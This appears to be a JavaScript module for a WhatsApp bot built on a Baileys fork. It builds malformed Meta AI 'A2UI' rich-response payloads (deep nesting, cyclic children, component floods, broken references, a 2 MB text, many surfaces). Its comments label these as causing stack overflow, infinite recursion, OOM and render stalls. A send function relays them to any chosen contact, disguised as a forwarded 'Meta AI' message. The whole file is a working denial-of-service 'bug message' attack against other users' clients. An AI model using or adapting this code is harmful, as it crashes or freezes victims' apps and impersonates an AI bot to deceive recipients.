// language: JavaScript, file: lib/a2uiBug.js
'use strict';

const crypto = require('crypto');
const { generateWAMessageFromContent } = require('@itsliaaa/baileys');

function buildSurfaceRaw({ catalog = 1, content, model = {}, fallback = 'x' }) {
    const surfaceId = 's' + Math.floor(Math.random() * 1e9);
    const ui = [
        {
            version: '1.0',
            createSurface: {
                surfaceId,
                catalogId: `https://meta.ai/a2ui/catalogs/meta_ai/v${catalog}/catalog.json`
            }
        },
        ...(Object.keys(model).length ? [{
            version: '1.0',
            updateDataModel: { surfaceId, path: '/', value: model }
        }] : []),
        {
            version: '1.0',
            updateComponents: { surfaceId, components: content }
        }
    ];

    return {
        __typename: 'GenAIUnifiedResponseSection',
        view_model: {
            __typename: 'GenAISingleLayoutViewModel',
            primitive: {
                __typename: 'GenAIDeclarativeUIPrimitive',
                format: 'a2ui/1.0',
                version: 2,
                uuid: crypto.randomUUID(),
                is_streaming: 0,
                fallback_text: fallback,
                ui_json: JSON.stringify(ui)
            }
        }
    };
}

// 1. Deep nested Column chain — stack overflow / layout freeze
function buildDeepNest(depth = 500) {
    const components = [{ id: 'root', component: 'Column', children: ['c0'] }];
    for (let i = 0; i < depth; i++) {
        components.push({
            id: `c${i}`,
            component: 'Column',
            children: i === depth - 1 ? ['leaf'] : [`c${i + 1}`]
        });
    }
    components.push({ id: 'leaf', component: 'Text', text: 'x' });
    return buildSurfaceRaw({ content: components });
}

// 2. Cyclic children — infinite render recursion
function buildCycle() {
    return buildSurfaceRaw({
        content: [
            { id: 'root', component: 'Column', children: ['a'] },
            { id: 'a', component: 'Column', children: ['b'] },
            { id: 'b', component: 'Column', children: ['a'] }
        ]
    });
}

// 3. Component flood — OOM / render stall
function buildFlood(count = 5000) {
    const components = [{ id: 'root', component: 'Column', children: [] }];
    const kids = [];
    for (let i = 0; i < count; i++) {
        kids.push(`t${i}`);
        components.push({
            id: `t${i}`,
            component: 'CheckBox',
            label: 'x'.repeat(200),
            value: false
        });
    }
    components[0].children = kids;
    return buildSurfaceRaw({ content: components });
}

// 4. Broken paths / huge calc expression
function buildBrokenRefs() {
    return buildSurfaceRaw({
        model: { a: null },
        content: [
            { id: 'root', component: 'Column', children: ['missing1', 'missing2'] },
            { id: 't1', component: 'Text', text: { '@path': '/does/not/exist/deep' } },
            { id: 't2', component: 'TextField', value: { '@call': 'calc', args: { expression: '('.repeat(400) } } }
        ]
    });
}

// 5. Giant text payload — parse / memory stall
function buildGiantText(len = 2 * 1024 * 1024) {
    return buildSurfaceRaw({
        content: [
            { id: 'root', component: 'Column', children: ['t'] },
            { id: 't', component: 'Text', text: 'A'.repeat(len) }
        ]
    });
}

// 6. Many surfaces in one message — multi-surface parser pressure
function buildMultiSurface(count = 50) {
    const sections = [];
    for (let i = 0; i < count; i++) {
        sections.push(buildSurfaceRaw({
            content: [
                { id: 'root', component: 'Column', children: ['t'] },
                { id: 't', component: 'Text', text: 'S' + i }
            ]
        }));
    }
    return sections;
}

async function sendA2UIBug(sock, jid, sectionOrArray, opts = {}) {
    const sections = Array.isArray(sectionOrArray) ? sectionOrArray : [sectionOrArray];
    const data = {
        __typename: 'GenAIUnifiedResponse',
        response_id: crypto.randomUUID(),
        sections
    };

    const payload = {
        botForwardedMessage: {
            message: {
                richResponseMessage: {
                    messageType: 1,
                    unifiedResponse: {
                        data: Buffer.from(JSON.stringify(data)).toString('base64')
                    },
                    contextInfo: {
                        forwardingScore: 1,
                        isForwarded: true,
                        forwardOrigin: 'META_AI',
                        forwardedAiBotMessageInfo: {
                            botName: 'Meta AI',
                            botJid: '13135550002@s.whatsapp.net',
                            creatorName: ''
                        }
                    }
                }
            }
        }
    };

    const wrapped = generateWAMessageFromContent(jid, payload, {
        userJid: sock.user?.id,
        quoted: opts.quoted
    });

    return sock.relayMessage(jid, wrapped.message, { messageId: wrapped.key.id });
}

module.exports = {
    buildSurfaceRaw,
    buildDeepNest,
    buildCycle,
    buildFlood,
    buildBrokenRefs,
    buildGiantText,
    buildMultiSurface,
    sendA2UIBug
};